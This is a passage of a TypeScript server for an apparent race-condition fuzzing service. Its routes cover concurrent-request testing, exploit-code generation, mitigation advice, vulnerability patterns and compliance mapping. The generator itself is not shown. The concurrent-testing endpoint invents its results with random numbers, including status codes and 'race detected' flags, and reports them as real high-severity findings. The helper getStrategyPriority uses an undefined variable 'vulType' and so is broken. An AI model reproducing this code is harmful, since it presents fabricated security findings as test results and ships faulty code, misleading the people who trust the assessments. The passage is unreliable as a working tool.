        const startTime = Date.now();
        
        // Simulate concurrent request testing
        const results = config.endpoints.map((ep, idx) => ({
          requestId: idx + 1,
          endpoint: ep.url,
          method: ep.method,
          status: Math.random() > 0.3 ? 200 : (Math.random() > 0.5 ? 409 : 500),
          responseTime: Math.floor(Math.random() * 500) + 50,
          timestamp: new Date(Date.now() + idx).toISOString(),
          raceDetected: Math.random() > 0.7
        }));

        const raceDetected = results.some(r => r.raceDetected);
        const statusCodes = [...new Set(results.map(r => r.status))];
        const inconsistentResponses = statusCodes.length > 1;

        const result = {
          success: true,
          config: {
            totalEndpoints: config.endpoints.length,
            concurrencyLevel: config.concurrencyLevel,
            timingStrategy: config.timingStrategy
          },
          summary: {
            totalRequests: results.length,
            successful: results.filter(r => r.status >= 200 && r.status < 300).length,
            failed: results.filter(r => r.status >= 400).length,
            raceConditionsDetected: results.filter(r => r.raceDetected).length,
            averageResponseTime: Math.round(
              results.reduce((sum, r) => sum + r.responseTime, 0) / results.length
            ),
            statusDistribution: statusCodes.reduce((acc, code) => {
              acc[code] = results.filter(r => r.status === code).length;
              return acc;
            }, {} as Record<number, number>)
          },
          details: results,
          findings: [
            ...(raceDetected ? [{
              type: 'Race Condition Detected',
              severity: 'high',
              description: 'Inconsistent behavior observed under concurrent load'
            }] : []),
            ...(inconsistentResponses ? [{
              type: 'Inconsistent Responses',
              severity: 'medium',
              description: `Multiple response codes observed: ${statusCodes.join(', ')}`
            }] : [])
          ],
          recommendations: [
            ...(raceDetected ? ['Implement proper synchronization mechanisms'] : []),
            ...(inconsistentResponses ? ['Investigate cause of response variability'] : []),
            'Consider implementing circuit breakers for failed requests',
            'Add retry logic with exponential backoff'
          ],
          timestamp: new Date().toISOString(),
          executionTimeMs: Date.now() - startTime
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/exploit/generate - Generate Exploit Code
      // ================================================================
      if (path === '/api/exploit/generate' && method === 'POST') {
        const request: ExploitGenerateRequest = await req.json();
        
        const exploitCode = generateExploitCode(request);
        
        const result = {
          success: true,
          exploitCode,
          metadata: {
            generatedAt: new Date().toISOString(),
            vulnerabilityType: request.vulnerabilityType,
            targetLanguage: request.targetLanguage,
            targetSystem: request.targetSystem,
            complexity: request.complexity,
            warning: 'FOR AUTHORIZED SECURITY TESTING ONLY'
          },
          usageInstructions: [
            'Review the generated code before execution',
            'Ensure you have authorization to test the target',
            'Run in isolated environment first',
            'Monitor target system during testing',
            'Document all findings responsibly'
          ]
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/detect/static-analysis - Static Analysis Patterns
      // ================================================================
      if (path === '/api/detect/static-analysis' && method === 'POST') {
        const request: StaticAnalysisRequest = await req.json();
        const result = performStaticAnalysis(request);
        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/mitigate/configure - Get Mitigation Config
      // ================================================================
      if (path === '/api/mitigate/configure' && method === 'POST') {
        const config: MitigationConfig = await req.json();
        
        // Select relevant mitigation strategies
        const relevantStrategies = Object.entries(MITIGATION_STRATEGIES)
          .map(([key, strategy]) => ({
            id: key,
            ...strategy,
            applicable: isStrategyApplicable(key, config.context),
            priority: getStrategyPriority(key, config.vulnerabilityType)
          }))
          .sort((a, b) => b.priority - a.priority);

        const result = {
          success: true,
          vulnerabilityType: config.vulnerabilityType,
          context: config.context,
          strategies: relevantStrategies,
          recommendedApproach: getRecommendedApproach(config),
          quickWins: [
            'Add unique database constraints for critical operations',
            'Implement basic rate limiting',
            'Use prepared statements with parameterized queries',
            'Add request idempotency keys'
          ],
          longTermRecommendations: [
            'Implement comprehensive code review for race conditions',
            'Add dynamic race detection tools to CI/CD pipeline',
            'Train team on concurrent programming best practices',
            'Establish security architecture guidelines for state management'
          ],
          complianceMapping: mapToComplianceFrameworks(config.complianceFramework || [])
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // GET /api/patterns/vulnerability - Vuln Pattern Library
      // ================================================================
      if (path === '/api/patterns/vulnerability' && method === 'GET') {
        const category = url.searchParams.get('category');
        const severity = url.searchParams.get('severity');
        
        let patterns = { ...VULNERABILITY_PATTERNS };
        
        // Filter by category if specified
        if (category && patterns[category as keyof typeof patterns]) {
          patterns = { [category]: patterns[category as keyof typeof patterns] };
        }
        
        // Flatten and filter
        let allPatterns: typeof VULNERABILITY_PATTERNS.toctou = [];
        for (const catPatterns of Object.values(patterns)) {
          allPatterns = [...allPatterns, ...catPatterns];
        }
        
        // Filter by severity if specified
        if (severity) {
          allPatterns = allPatterns.filter(p => p.severity === severity);
        }

        const result = {
          success: true,
          categories: Object.keys(VULNERABILITY_PATTERNS),
          totalPatterns: allPatterns.length,
          patterns: allPatterns,
          statistics: {
            bySeverity: {
              critical: allPatterns.filter(p => p.severity === 'critical').length,
              high: allPatterns.filter(p => p.severity === 'high').length,
              medium: allPatterns.filter(p => p.severity === 'medium').length,
              low: allPatterns.filter(p => p.severity === 'low').length
            },
            byCategory: Object.fromEntries(
              Object.entries(VULNERABILITY_PATTERNS).map(([k, v]) => [k, v.length])
            )
          }
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // GET /api/cases/studies - Case Studies Database
      // ================================================================
      if (path === '/api/cases/studies' && method === 'GET') {
        const category = url.searchParams.get('category');
        const year = url.searchParams.get('year');
        
        let studies = [...CASE_STUDIES];
        
        if (category) {
          studies = studies.filter(s => s.category.toLowerCase() === category.toLowerCase());
        }
        
        if (year) {
          studies = studies.filter(s => s.year.toString() === year);
        }

        const result = {
          success: true,
          totalCases: CASE_STUDIES.length,
          filteredCount: studies.length,
          cases: studies,
          categories: [...new Set(CASE_STUDIES.map(s => s.category))],
          years: [...new Set(CASE_STUDIES.map(s => s.year))].sort((a, b) => b - a),
          summary: {
            bySeverity: {
              critical: CASE_STUDIES.filter(s => s.severity === 'critical').length,
              high: CASE_STUDIES.filter(s => s.severity === 'high').length,
              medium: CASE_STUDIES.filter(s => s.severity === 'medium').length
            },
            byCategory: Object.fromEntries(
              Object.entries(CASE_STUDIES.reduce((acc, s) => {
                acc[s.category] = (acc[s.category] || 0) + 1;
                return acc;
              }, {} as Record<string, number>))
            )
          }
        };

        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // POST /api/reports/assessment - Race Condition Assessment
      // ================================================================
      if (path === '/api/reports/assessment' && method === 'POST') {
        const request: AssessmentRequest = await req.json();
        const result = generateAssessment(request);
        return Response.json(result, { headers: corsHeaders });
      }

      // ================================================================
      // GET /api/health - Health Check
      // ================================================================
      if (path === '/api/health' && method === 'GET') {
        return Response.json({
          status: 'healthy',
          service: 'race-condition-fuzzer',
          version: '1.0.0',
          port: PORT,
          uptime: process.uptime(),
          timestamp: new Date().toISOString(),
          capabilities: [
            'TOCTOU Fuzzing',
            'Web Race Condition Testing',
            'Concurrent Request Testing',
            'Exploit Code Generation',
            'Static Analysis',
            'Mitigation Configuration',
            'Pattern Library',
            'Case Studies',
            'Assessment Reports'
          ]
        }, { headers: corsHeaders });
      }

      // Default 404
      return Response.json({
        error: 'Not Found',
        message: `Unknown endpoint: ${method} ${path}`,
        availableEndpoints: [
          'POST /api/fuzz/toctou',
          'POST /api/fuzz/web-race',
          'POST /api/fuzz/concurrent',
          'POST /api/exploit/generate',
          'POST /api/detect/static-analysis',
          'POST /api/mitigate/configure',
          'GET /api/patterns/vulnerability',
          'GET /api/cases/studies',
          'POST /api/reports/assessment',
          'GET /api/health'
        ]
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Error processing request:', error);
      return Response.json({
        error: 'Internal Server Error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`✅ Race Condition Fuzzer is running on http://localhost:${PORT}`);
console.log(`📋 Available endpoints:`);
console.log(`   POST /api/fuzz/toctou - TOCTOU Fuzzer`);
console.log(`   POST /api/fuzz/web-race - Web Race Condition Tester`);
console.log(`   POST /api/fuzz/concurrent - Concurrent Request Tester`);
console.log(`   POST /api/exploit/generate - Generate Exploit Code`);
console.log(`   POST /api/detect/static-analysis - Static Analysis`);
console.log(`   POST /api/mitigate/configure - Mitigation Config`);
console.log(`   GET /api/patterns/vulnerability - Pattern Library`);
console.log(`   GET /api/cases/studies - Case Studies`);
console.log(`   POST /api/reports/assessment - Assessment Report`);
console.log(`   GET /api/health - Health Check`);

// Helper functions for mitigation
function isStrategyApplicable(strategy: string, context: string): boolean {
  const mapping: Record<string, string[]> = {
    locking: ['web-application', 'file-system', 'database', 'api', 'operating-system'],
    atomic: ['database', 'api', 'web-application'],
    idempotent: ['api', 'web-application'],
    optimistic: ['database', 'api', 'web-application'],
    transactions: ['database', 'api']
  };
  
  return mapping[strategy]?.includes(context) ?? true;
}

function getStrategyPriority(strategy: string, vulnType: string): number {
  const priorities: Record<string, Record<string, number>> = {
    toctou: { atomic: 10, locking: 8, idempotent: 5 },
    'web-race': { transactions: 10, atomic: 9, optimistic: 8, idempotent: 7, locking: 6 },
    'check-then-act': { atomic: 10, transactions: 9, optimistic: 8 },
    'double-fetch': { idempotent: 10, atomic: 8, locking: 6 },
    'thread-safety': { locking: 10, atomic: 8 },
    default: { locking: 5, atomic: 5, idempotent: 5, optimistic: 5, transactions: 5 }
  };
  
  return priorities[vulType]?.[strategy] ?? priorities.default[strategy] ?? 5;
}

function getRecommendedApproach(config: MitigationConfig): object {
  const approaches: Record<string, object> = {
    'toctou-file': {
      primary: 'Atomic File Operations',
      description: 'Combine check and use into single atomic operation',
      steps: [
        'Replace access()+open() with direct open() and error handling',
        'Use O_CREAT | O_EXCL for atomic file creation',
        'Validate file identity after opening with fstat()',
        'Use secure temporary file routines (mkstemp, tmpfile)'
      ]
    },
    'web-race-business': {
      primary: 'Database-Level Atomicity',
      description: 'Ensure business logic operations are atomic at database level',
      steps: [
        'Use UPDATE...WHERE conditions for check-then-act',
        'Wrap multi-step operations in transactions',
        'Use appropriate isolation level (SERIALIZABLE for financial)',
        'Add unique constraints to prevent duplicates'
      ]
    },
    'general-concurrency': {
      primary: 'Layered Defense',
      description: 'Apply multiple complementary strategies',
      steps: [
        'Implement proper locking at application level',
        'Add database constraints as safety net',
        'Design idempotent operations where possible',
        'Add monitoring for anomaly detection'
      ]
    }
  };
  
  const key = `${config.vulnerabilityType}-${config.context}`;
  return approaches[key] || approaches['general-concurrency'];
}

function mapToComplianceFrameworks(frameworks: string[]): object {
  const mappings: Record<string, object> = {
    'OWASP': {
      control: 'A05:2021 - Security Misconfiguration',
      requirement: 'Proper session management and concurrency control',
      mapping: 'Race conditions can lead to security misconfiguration exploitation'
    },
    'PCI-DSS': {
      control: 'Requirement 6.5.4 - Improper Access Control',
      requirement: 'Atomic financial transactions',
      mapping: 'Financial race conditions violate PCI transaction integrity requirements'
    },
    'SOC2': {
      control: 'CC6.1 - Logical Security',
      requirement: 'System integrity controls',
      mapping: 'Race conditions threaten system integrity principle'
    },
    'ISO-27001': {
      control: 'A.14.1.1 - Information Security Requirements',
      requirement: 'Control access to information',
      mapping: 'Race conditions can bypass access controls'
    },
    'GDPR': {
      control: 'Article 32 - Security of Processing',
      requirement: 'Appropriate technical measures',
      mapping: 'Data integrity compromised by race conditions'
    }
  };
  
  return frameworks.reduce((acc, fw) => {
    if (mappings[fw]) {
      acc[fw] = mappings[fw];
    }
    return acc;
  }, {} as Record<string, object>);
}

export { server, PORT };
